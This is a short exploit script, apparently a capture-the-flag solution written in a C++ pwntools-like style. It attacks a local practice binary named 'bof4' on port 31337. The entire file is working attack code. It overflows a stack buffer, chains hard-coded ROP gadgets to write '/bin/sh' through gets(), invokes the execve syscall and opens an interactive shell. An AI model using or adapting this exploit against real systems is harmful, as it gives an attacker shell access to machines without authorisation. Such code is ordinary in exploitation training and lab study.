#include <pwntools.h>

int main() {
    // Target
    context.binary = "./bof4";
    context.host = "127.0.0.1";
    context.port = 31337;

    // Debug: before gets() and execve syscall
    context.gdbscript = R"(
        b *0x4011b3
        b *0x404546
    )";

    // Gadgets for this specific binary
    constexpr auto OFFSET = 88;
    constexpr auto RET = 0x401002;
    constexpr auto POP_RDI = 0x40220e;
    constexpr auto POP_RSI = 0x4015ae;
    constexpr auto POP_RAX = 0x401001;
    constexpr auto POP_RDX_SKIP40 = 0x4043e4;
    constexpr auto SYSCALL_RET = 0x404546;
    constexpr auto GETS = 0x401510;
    constexpr auto SH = 0x407e80;

    auto io = start();

    bytes payload = flat(
        at(OFFSET, RET),
        POP_RDI, SH, GETS,
        POP_RAX, 59,
        POP_RDI, SH,
        POP_RSI, 0,
        POP_RDX_SKIP40, 0,
        padding('B', 40),
        SYSCALL_RET
    );

    io.sendline(payload);
    io.sendline("/bin/sh");
    io.interactive();
}